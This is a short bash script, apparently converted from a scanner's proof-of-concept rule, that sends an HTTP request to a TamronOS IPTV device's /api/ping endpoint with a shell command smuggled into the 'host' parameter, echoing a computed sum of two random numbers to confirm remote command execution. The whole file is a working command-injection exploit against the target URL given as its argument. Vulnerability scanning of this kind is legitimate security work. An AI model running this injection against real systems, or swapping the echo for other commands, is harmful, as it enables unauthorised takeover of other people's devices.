#!/bin/bash
# Converted from pocs\tamronos-iptv-rce.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))
r2=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/api/ping?count=5&host=;echo%20$(expr%20$r1%20%2b%20$r2):$r1:$r1;&port=80&source=1.1.1.1&type=icmp"
